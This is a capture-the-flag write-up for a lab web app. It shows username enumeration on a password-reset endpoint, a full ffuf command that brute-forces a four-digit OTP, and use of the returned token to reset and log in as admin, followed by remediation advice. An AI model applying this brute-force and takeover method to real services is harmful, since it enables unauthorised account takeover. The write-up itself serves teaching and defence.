# Cheesy Does It — CTF Write-up

## Challenge Summary

Cheesy Does It is a pizza-themed web application with a login page.

The first page was a login form, and from there the site exposed a password reset page. The reset flow allowed a user to request an OTP, verify that OTP, receive a reset token, and then set a new password.

The issue was that the reset flow was too easy to attack. The forgot password endpoint revealed valid usernames, and the OTP verification endpoint accepted many guesses without blocking the attack. By finding the admin username, brute-forcing the OTP, and using the returned reset token, I was able to reset the admin password and authenticate as admin.

## Initial Recon

After opening the lab, I landed on the login page.

![login page](images/login_page.png)

The login page included a way to reach the password reset flow. I opened Burp and watched the traffic while using that reset page.

![reset password page](images/reset_password_page.png)

The frontend sent JSON requests to the backend API.

The first useful endpoint was:

```http
POST /api/forgot-password
```

I tested a random username first:

```json
{"username":"tester"}
```

The response was:

```json
{"error":"User not found"}
```

Then I tried the admin username:

```json
{"username":"admin"}
```

This time the response changed:

```json
{"message":"OTP sent to your registered email address"}
```

That confirmed username enumeration. The application clearly told me when a username existed.

## OTP Verification

The next endpoint handled OTP verification:

```http
POST /api/verify-otp
```

A normal failed attempt looked like this:

```json
{"username":"admin","otp":"1234"}
```

Response:

```json
{"error":"Invalid or expired OTP"}
```

The OTP was only four digits, so the search space was small: `0000` to `9999`.

Burp Community Intruder would be slow for this, so I used `ffuf` and proxied it through Burp. This gave me fast fuzzing while still saving the useful traffic in Burp history.

```bash
ffuf \
  -w numbers.txt \
  -u 'https://lab-1783251741495-m0pce6.labs-app.bugforge.io/api/verify-otp' \
  -X POST \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","otp":"FUZZ"}' \
  -mc all \
  -fc 400 \
  -t 50 \
  -x http://127.0.0.1:8080
```

The important part was filtering out the failed `400` responses:

```text
-mc all     match all responses
-fc 400     hide failed OTP attempts
-t 50       use 50 threads
-x          proxy traffic through Burp
```

The valid OTP stood out because it returned `200 OK` instead of `400 Bad Request`:

```text
3849                    [Status: 200, Size: 54, Words: 1, Lines: 1, Duration: 321ms]
```

## Getting the Reset Token

The successful OTP request was:

```http
POST /api/verify-otp
```

```json
{"username":"admin","otp":"3849"}
```

The server returned a reset token:

```json
{"reset_token":"147f98a6-cf13-4fe3-b9ec-26a1dee3cb9f"}
```

This was the key step. Once I had the reset token, I could set a new password for the admin account.

## Resetting the Admin Password

I sent the reset token to the reset password endpoint:

```http
POST /api/reset-password
```

Request body:

```json
{
  "username": "admin",
  "reset_token": "147f98a6-cf13-4fe3-b9ec-26a1dee3cb9f",
  "new_password": "password123"
}
```

The response confirmed that the password was changed:

```json
{"message":"Password reset successfully"}
```

## Authenticating as Admin

After resetting the password, I submitted the new credentials to the login endpoint:

```http
POST /api/login
```

```json
{"username":"admin","password":"password123"}
```

The request succeeded and returned an admin JWT plus the admin user object.

Inside the response, the flag appeared in the admin user fields:

```json
{
  "username": "admin",
  "email": "bug{VGJKO7vKaUEnDDJuH90M1tR6KzURoBtm}",
  "address": "bug{VGJKO7vKaUEnDDJuH90M1tR6KzURoBtm}",
  "role": "admin"
}
```

![admin auth](images/admin_auth.png)

## Flag

```text
bug{VGJKO7vKaUEnDDJuH90M1tR6KzURoBtm}
```

## Root Cause

The password reset flow had multiple weaknesses:

* The forgot password endpoint revealed whether a username existed
* The OTP was only four digits
* The OTP verification endpoint did not have effective rate limiting or lockout
* A valid OTP immediately returned a reset token
* The reset token could be used to set a new password for the admin account

The vulnerable flow looked like this:

```text
known username -> brute-force OTP -> receive reset token -> reset password -> authenticate
```

The short OTP was not the only problem. A four-digit OTP becomes much easier to exploit when the server allows many guesses without slowing down or blocking the attacker.

## Impact

The vulnerability allowed full account takeover of the admin user.

In this challenge, taking over the admin account exposed the flag. In a real application, the same issue could allow an attacker to access private user data, change account passwords, view orders, modify admin-only resources, or take control of privileged accounts.

## Remediation

The application should harden the password reset flow.

Recommended fixes:

* Do not reveal whether a username exists
* Use a generic forgot password response for all users
* Use longer, random OTPs
* Add strict rate limiting to OTP verification
* Lock or slow down verification after repeated failures
* Expire OTPs quickly
* Bind reset tokens to a short lifetime and one-time use
* Alert on high-volume OTP attempts
* Require additional verification for privileged accounts
* Avoid returning sensitive reset tokens directly unless the flow requires it

A safer forgot password response would be:

```json
{"message":"If the account exists, a reset code has been sent"}
```

That prevents username enumeration.

## Conclusion

Cheesy Does It had a weak password reset flow.

The reset page was reachable from the first login page. The forgot password endpoint revealed that `admin` was a valid username. The OTP verification endpoint accepted repeated guesses, so I used `ffuf` to brute-force the four-digit OTP through Burp.

The valid OTP was:

```text
3849
```

Submitting it returned a reset token, which allowed me to reset the admin password to:

```text
password123
```

After authenticating as admin, the flag was visible in the returned user data.

This was an account takeover through username enumeration and OTP brute force.
